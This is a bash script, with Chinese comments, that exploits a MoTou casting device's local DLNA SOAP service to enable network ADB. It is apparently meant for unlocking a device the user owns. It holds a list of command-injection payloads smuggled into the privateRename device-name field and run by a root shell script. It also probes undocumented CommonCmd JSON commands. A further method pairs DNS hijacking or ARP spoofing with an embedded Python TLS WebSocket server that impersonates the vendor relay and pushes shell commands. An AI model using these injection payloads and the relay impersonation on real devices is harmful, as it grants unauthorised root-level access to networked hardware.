#!/bin/bash
# ================================================================================
# 魔投(MoTou)设备 —— 本地 ADB 开启 (替代云端下发)
# ================================================================================
#
# ▌背景:
#   官方流程: privateRemoteDiagnosis → ras-nopoll连接relay → 云端下发ADB开启命令
#   本脚本: 通过本地 DLNA SOAP 接口直接下发, 不依赖阿里云后端
#
# ▌设备端关键证据 (system-sign.img 逆向):
#   1. my_system() 使用 popen() 执行 shell 命令
#   2. Shell脚本(root): NEW_NAME=$PARAMETER1; settings put system device_name $NEW_NAME
#      ↑ 未加引号! 分号注入可行
#   3. stopras命令(反推ADB开启): settings put global adb_enabled 1; start adbd
#   4. init.common.rc: on boot → setprop service.adb.tcp.port 5555 (已预设)
#   5. init.usb.rc: on property:sys.usb.config=adb → start adbd
#
# ▌方案优先级:
#   方法1: privateRename 命令注入 (P0 - 证据最强)
#   方法2: CommonCmd 私有扩展命令
#   方法3: privateRemoteDiagnosis + DNS劫持 + 本地relay
#   方法4: privateRemoteDiagnosis + 重启 (依赖云端, 最后手段)
#
# 使用: ./enable_adb.sh [设备IP]
# ================================================================================

set -o pipefail

IP="${1:-192.168.1.46}"
PORT=7300
BASE="http://$IP:$PORT/motou"
TIMEOUT=5
ADB_PORT=5555

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; NC='\033[0m'
info()  { echo -e "${CYAN}[*]${NC} $1"; }
ok()    { echo -e "${GREEN}[+]${NC} $1"; }
warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
fail()  { echo -e "${RED}[-]${NC} $1"; }

# ================================================================================
# 通用 SOAP 发送函数
# ================================================================================
motou() {
    local cmd="$1" val="$2"
    curl -s --connect-timeout $TIMEOUT -X POST "$BASE/svc/upnp-org/MoTouSettingService/action" \
      -H 'Content-Type: text/xml; charset="utf-8"' \
      -H 'SOAPAction: "urn:schemas-upnp-org:service:MoTouSettingService:1#MoTouSettingEvents"' \
      --data-binary "<?xml version=\"1.0\" encoding=\"utf-8\"?><s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"><s:Body><u:MoTouSettingEvents xmlns:u=\"urn:schemas-upnp-org:service:MoTouSettingService:1\"><cmd>$cmd</cmd><value>$val</value></u:MoTouSettingEvents></s:Body></s:Envelope>" 2>/dev/null
}

motou_commoncmd() {
    local json="$1"
    curl -s --connect-timeout $TIMEOUT -X POST "$BASE/svc/upnp-org/AVTransport/action" \
      -H 'Content-Type: text/xml; charset="utf-8"' \
      -H 'SOAPAction: "urn:schemas-upnp-org:service:AVTransport:1#CommonCmd"' \
      --data-binary "<?xml version=\"1.0\" encoding=\"utf-8\"?><s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"><s:Body><u:CommonCmd xmlns:u=\"urn:schemas-upnp-org:service:AVTransport:1\"><InstanceID>0</InstanceID><CommandData>$json</CommandData></u:CommonCmd></s:Body></s:Envelope>" 2>/dev/null
}

check_adb() {
    nc -z -w3 "$IP" $ADB_PORT 2>/dev/null
}

# ================================================================================
# 前置检查
# ================================================================================
echo ""
echo "═══════════════════════════════════════════════════════════"
echo " 魔投设备本地 ADB 开启 (替代云端下发)"
echo " 目标: $IP:$ADB_PORT"
echo "═══════════════════════════════════════════════════════════"
echo ""

info "检查设备连通性..."
if ! ping -c 1 -W 2 "$IP" > /dev/null 2>&1; then
    fail "设备 $IP 不可达"
    exit 1
fi
ok "设备在线"

if ! nc -z -w3 "$IP" $PORT 2>/dev/null; then
    warn "端口 $PORT 不通，尝试 7310..."
    PORT=7310
    BASE="http://$IP:$PORT/motou"
    if ! nc -z -w3 "$IP" $PORT 2>/dev/null; then
        fail "DLNA 端口 7300/7310 均不通"
        exit 1
    fi
fi
ok "DLNA 端口: $PORT"

if check_adb; then
    ok "ADB 端口 $ADB_PORT 已开放! 无需操作。"
    echo "    adb connect $IP:$ADB_PORT"
    exit 0
fi
info "ADB 端口 $ADB_PORT 未开放，开始本地下发..."
echo ""

# ================================================================================
# 方法1: privateRename 命令注入
# ================================================================================
# 原理: 设备端 shell 脚本 (root):
#   PARAMETER=$1; PARAMETER=${PARAMETER%:*}; TMP=$1; PARAMETER1=${TMP#*:}
#   elif [ "$PARAMETER" = "rename" ]; then
#       NEW_NAME=$PARAMETER1
#       settings put system device_name $NEW_NAME    ← 未加引号!
#
# 如果 DLNA handler 调用: script.sh "rename:<value>"
# 那么 value 中的分号会被 shell 解析为命令分隔符
#
# 证据: my_system() 使用 popen(), 脚本以 root 运行

method_rename_injection() {
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo " [方法1] privateRename 命令注入"
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo ""
    info "原理: settings put system device_name \$NEW_NAME (未加引号)"
    info "注入: value 中分号被 shell 解析为命令分隔符"
    echo ""

    # 注入 payload 列表 (按可能性排序)
    # 注意: SOAP XML 中 < > & 需要转义, 但分号/空格不需要
    local -a payloads=(
        # 最直接: settings + start
        'x;settings put global adb_enabled 1;start adbd'
        # setprop 触发 init.usb.rc
        'x;setprop persist.sys.usb.config adb'
        # 完整组合
        'x;settings put global adb_enabled 1;setprop service.adb.tcp.port 5555;start adbd'
        # setprop sys.usb.config 直接触发
        'x;setprop sys.usb.config adb'
        # 用 && 替代分号
        'x&&settings put global adb_enabled 1&&start adbd'
        # 用换行符 (URL编码可能被解析)
        'x
settings put global adb_enabled 1
start adbd'
        # 反引号命令替换
        'x`settings put global adb_enabled 1`'
        # $() 命令替换
        'x$(settings put global adb_enabled 1)'
    )

    local -a labels=(
        "分号注入: settings+start"
        "分号注入: setprop persist"
        "分号注入: 完整组合"
        "分号注入: setprop sys"
        "&&注入: settings+start"
        "换行注入"
        "反引号命令替换"
        "\$()命令替换"
    )

    for i in "${!payloads[@]}"; do
        info "尝试 [${labels[$i]}]..."
        local resp
        resp=$(motou "privateRename" "${payloads[$i]}")
        # 打印响应 (调试用)
        if [ -n "$resp" ]; then
            echo "    响应: $(echo "$resp" | grep -o 'settingResult>[^<]*' | head -1 | sed 's/settingResult>//')"
        fi
        sleep 2
        if check_adb; then
            ok "方法1 成功! payload: ${labels[$i]}"
            return 0
        fi
    done

    echo ""
    # 额外尝试: 先 privateRemoteDiagnosis 再注入
    info "额外: 先开启工程模式再注入..."
    motou "privateRemoteDiagnosis" "" > /dev/null 2>&1
    sleep 2
    for i in 0 1 2 3; do
        motou "privateRename" "${payloads[$i]}" > /dev/null 2>&1
        sleep 2
        if check_adb; then
            ok "方法1 成功! (工程模式后注入)"
            return 0
        fi
    done

    warn "方法1 未生效"
    return 1
}

# ================================================================================
# 方法2: CommonCmd 私有扩展
# ================================================================================
# 原理: AVTransport 的 CommonCmd 接受任意 JSON
#       设备端可能将 JSON 传递给命令处理器

method_commoncmd() {
    echo ""
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo " [方法2] CommonCmd AVTransport 私有扩展"
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo ""

    local -a payloads=(
        '{"cmd":"startRas"}'
        '{"cmd":"rename","value":"x;settings put global adb_enabled 1;start adbd"}'
        '{"cmd":"shell","data":"settings put global adb_enabled 1"}'
        '{"cmd":"setprop","key":"persist.sys.usb.config","value":"adb"}'
        '{"cmd":"setprop","key":"sys.usb.config","value":"adb"}'
        '{"cmd":"settings","table":"global","key":"adb_enabled","value":"1"}'
        '{"action":"enableAdb"}'
        '{"cmd":"adb","action":"enable"}'
    )

    for payload in "${payloads[@]}"; do
        info "CommonCmd: $payload"
        local resp
        resp=$(motou_commoncmd "$payload")
        if [ -n "$resp" ]; then
            echo "    响应: $(echo "$resp" | head -c 200)"
        fi
        sleep 1
        if check_adb; then
            ok "方法2 成功! payload: $payload"
            return 0
        fi
    done

    warn "方法2 未生效"
    return 1
}

# ================================================================================
# 方法3: privateRemoteDiagnosis + DNS劫持 + 本地WebSocket relay
# ================================================================================
# 原理:
#   1. privateRemoteDiagnosis → 设备启动 ras-nopoll
#   2. ras-nopoll 连接 wss://ra.yunos.com:443/client/?type=uuid&value=<UUID>
#   3. 如果我们能劫持 DNS 解析, 让 ra.yunos.com 指向本机
#   4. 在本机搭建 WebSocket relay, 发送 ADB 开启命令
#
# 前提: 需要能控制设备的 DNS (路由器设置 或 ARP欺骗)

method_dns_relay() {
    echo ""
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo " [方法3] DNS劫持 + 本地WebSocket relay"
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo ""

    # Step 1: 获取设备 UUID
    info "Step 1: 获取设备 UUID..."
    local resp
    resp=$(motou "privateGetSystemInfo" "")
    local uuid=""
    uuid=$(echo "$resp" | grep -oE '[A-F0-9]{32}' | head -1)
    if [ -z "$uuid" ]; then
        uuid=$(echo "$resp" | grep -oE '[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}' | head -1)
    fi
    if [ -z "$uuid" ]; then
        warn "未能提取 UUID, 响应:"
        echo "    $(echo "$resp" | head -c 300)"
        # 仍然继续, 因为 relay 可能不需要精确 UUID
        uuid="UNKNOWN"
    else
        ok "UUID: $uuid"
    fi

    # Step 2: 触发 privateRemoteDiagnosis
    info "Step 2: 触发 privateRemoteDiagnosis (启动 ras-nopoll)..."
    resp=$(motou "privateRemoteDiagnosis" "")
    if echo "$resp" | grep -q '"success":true\|"errCode":0'; then
        ok "工程模式已开启, ras-nopoll 应该已启动"
    else
        warn "响应: $(echo "$resp" | head -c 200)"
    fi
    sleep 3

    # Step 3: 检查本机是否有 python3 (用于 WebSocket 服务)
    if ! command -v python3 > /dev/null 2>&1; then
        warn "需要 python3 来搭建本地 relay"
        return 1
    fi

    # Step 4: 获取本机 IP (设备网关方向)
    local LOCAL_IP
    LOCAL_IP=$(ifconfig | grep "inet " | grep -v 127.0.0.1 | awk '{print $2}' | head -1)
    if [ -z "$LOCAL_IP" ]; then
        warn "无法确定本机 IP"
        return 1
    fi
    ok "本机 IP: $LOCAL_IP"

    echo ""
    warn "═══ 需要手动操作 ═══"
    echo ""
    echo "  ras-nopoll 会连接 wss://ra.yunos.com:443"
    echo "  要劫持此连接, 需要以下任一方式:"
    echo ""
    echo "  方式A: 路由器 DNS 设置"
    echo "    将 ra.yunos.com 解析到 $LOCAL_IP"
    echo ""
    echo "  方式B: ARP 欺骗 + 本地 DNS"
    echo "    (需要额外工具, 如 dnsmasq + arpspoof)"
    echo ""
    echo "  DNS 劫持就绪后, 运行以下命令启动本地 relay:"
    echo ""
    echo "    python3 $0 --relay $LOCAL_IP"
    echo ""

    # 如果用户已经设置了 DNS 劫持, 直接启动 relay
    if [ "$2" = "--start-relay" ]; then
        start_local_relay "$LOCAL_IP"
        sleep 5
        if check_adb; then
            ok "方法3 成功!"
            return 0
        fi
    fi

    return 1
}

# 本地 WebSocket relay 服务 (模拟 ra.yunos.com)
start_local_relay() {
    local listen_ip="$1"
    info "启动本地 WebSocket relay (监听 443 端口)..."
    info "等待设备 ras-nopoll 连接..."

    python3 << 'RELAY_EOF'
import ssl, socket, struct, hashlib, base64, threading, sys, os, time

LISTEN_PORT = 443
ADB_CMDS = [
    "settings put global adb_enabled 1",
    "setprop service.adb.tcp.port 5555",
    "start adbd",
]

def ws_accept(conn):
    """完成 WebSocket 握手"""
    data = conn.recv(4096).decode(errors='ignore')
    key = ""
    for line in data.split('\r\n'):
        if 'Sec-WebSocket-Key:' in line:
            key = line.split(':', 1)[1].strip()
    if not key:
        conn.close()
        return False
    accept = base64.b64encode(
        hashlib.sha1((key + '258EAFA5-E914-47DA-95CA-5AB5DC11BE65').encode()).digest()
    ).decode()
    resp = (
        "HTTP/1.1 101 Switching Protocols\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Accept: {accept}\r\n"
        "Sec-WebSocket-Protocol: echo-protocol\r\n"
        "\r\n"
    )
    conn.send(resp.encode())
    return True

def ws_send(conn, msg):
    """发送 WebSocket 帧 (服务端不加掩码)"""
    payload = msg.encode()
    frame = bytearray([0x81])
    if len(payload) < 126:
        frame.append(len(payload))
    elif len(payload) < 65536:
        frame.append(126)
        frame.extend(struct.pack('>H', len(payload)))
    else:
        frame.append(127)
        frame.extend(struct.pack('>Q', len(payload)))
    frame.extend(payload)
    conn.send(bytes(frame))

def ws_recv(conn):
    """接收 WebSocket 帧"""
    try:
        header = conn.recv(2)
        if len(header) < 2:
            return None
        length = header[1] & 0x7F
        masked = header[1] & 0x80
        if length == 126:
            length = struct.unpack('>H', conn.recv(2))[0]
        elif length == 127:
            length = struct.unpack('>Q', conn.recv(8))[0]
        if masked:
            mask = conn.recv(4)
            data = conn.recv(length)
            return bytes([data[i] ^ mask[i%4] for i in range(length)]).decode(errors='ignore')
        return conn.recv(length).decode(errors='ignore')
    except:
        return None

def handle_client(conn, addr):
    print(f"[+] 设备连接: {addr}")
    if not ws_accept(conn):
        print("[-] WebSocket 握手失败")
        return
    print("[+] WebSocket 握手成功!")

    # 等待设备的第一条消息 (通常是注册/心跳)
    msg = ws_recv(conn)
    if msg:
        print(f"[<] 收到: {msg[:200]}")

    # 发送 ADB 开启命令
    time.sleep(1)
    for cmd in ADB_CMDS:
        print(f"[>] 发送: {cmd}")
        ws_send(conn, cmd)
        time.sleep(0.5)

    # 保持连接
    time.sleep(5)
    conn.close()
    print("[+] 连接已关闭, 检查 ADB 端口...")

# 生成自签名证书
os.system("openssl req -x509 -newkey rsa:2048 -keyout /tmp/relay_key.pem -out /tmp/relay_cert.pem -days 1 -nodes -subj '/CN=ra.yunos.com' 2>/dev/null")

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain('/tmp/relay_cert.pem', '/tmp/relay_key.pem')

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
try:
    server.bind(('0.0.0.0', LISTEN_PORT))
except PermissionError:
    print(f"[-] 端口 {LISTEN_PORT} 需要 root 权限, 尝试 8443...")
    LISTEN_PORT = 8443
    server.bind(('0.0.0.0', LISTEN_PORT))
server.listen(5)
print(f"[*] 监听 0.0.0.0:{LISTEN_PORT} (等待 ras-nopoll 连接...)")
print(f"[*] 确保设备 DNS 将 ra.yunos.com 解析到本机")

server.settimeout(60)
try:
    conn, addr = server.accept()
    ssl_conn = ctx.wrap_socket(conn, server_side=True)
    handle_client(ssl_conn, addr)
except socket.timeout:
    print("[-] 60秒内无连接, 设备可能未连接到此 relay")
finally:
    server.close()
RELAY_EOF
}

# ================================================================================
# 方法4: privateRemoteDiagnosis + 重启 (依赖云端配置)
# ================================================================================
method_diagnosis_reboot() {
    echo ""
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo " [方法4] privateRemoteDiagnosis + 重启"
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    warn "此方法依赖云端配置下发, 且会重启设备!"

    info "Step 1: privateRemoteDiagnosis..."
    local resp
    resp=$(motou "privateRemoteDiagnosis" "")
    echo "    响应: $(echo "$resp" | head -c 200)"
    sleep 2

    info "Step 2: 重启设备..."
    resp=$(motou "privateReboot" "")
    echo "    响应: $(echo "$resp" | head -c 200)"

    info "Step 3: 等待设备重启 (40秒)..."
    sleep 10
    echo -n "    等待恢复"
    for i in $(seq 1 20); do
        echo -n "."
        sleep 2
        if ping -c 1 -W 1 "$IP" > /dev/null 2>&1 && nc -z -w2 "$IP" $PORT 2>/dev/null; then
            echo ""
            ok "设备已恢复"
            break
        fi
    done
    echo ""
    sleep 5

    if check_adb; then
        ok "方法4 成功! (云端已下发ADB配置)"
        return 0
    fi
    warn "方法4 未生效 (云端未下发)"
    return 1
}

# ================================================================================
# 执行
# ================================================================================

# 处理 --relay 模式 (单独启动本地 relay)
if [ "$1" = "--relay" ]; then
    start_local_relay "${2:-0.0.0.0}"
    exit $?
fi

method_rename_injection && exit 0
method_commoncmd && exit 0

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo " 方法1/2 未立即生效"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
info "方法3 需要 DNS 劫持配合, 参考上面的说明"
echo ""
read -p "是否尝试方法4 (privateRemoteDiagnosis + 重启)? [y/N] " -n 1 -r
echo ""
if [[ $REPLY =~ ^[Yy]$ ]]; then
    method_diagnosis_reboot && exit 0
fi

# ================================================================================
# 最终状态
# ================================================================================
echo ""
echo "═══════════════════════════════════════════════════════════"
if check_adb; then
    ok "ADB 已开启!"
    echo "    adb connect $IP:$ADB_PORT"
else
    warn "自动方法未成功。诊断信息:"
    echo ""
    echo "  1. 确认 privateRename 响应中是否有 new_name_return"
    echo "     motou $IP privateRename TestName"
    echo "     → 如果返回 new_name_return, 说明设备处理了 rename"
    echo ""
    echo "  2. 确认 privateRemoteDiagnosis 是否生效"
    echo "     motou $IP privateRemoteDiagnosis"
    echo "     → 应返回 {\"data\":{\"time\":...},\"errCode\":0,\"success\":true}"
    echo ""
    echo "  3. 如果 rename 确实走了 shell 脚本, 检查设备固件版本"
    echo "     可能新版固件已修复注入 (加了引号或输入过滤)"
    echo ""
    echo "  4. 最终手段: DNS 劫持 + 本地 relay"
    echo "     python3 $0 --relay <本机IP>"
    echo ""
fi
echo "═══════════════════════════════════════════════════════════"
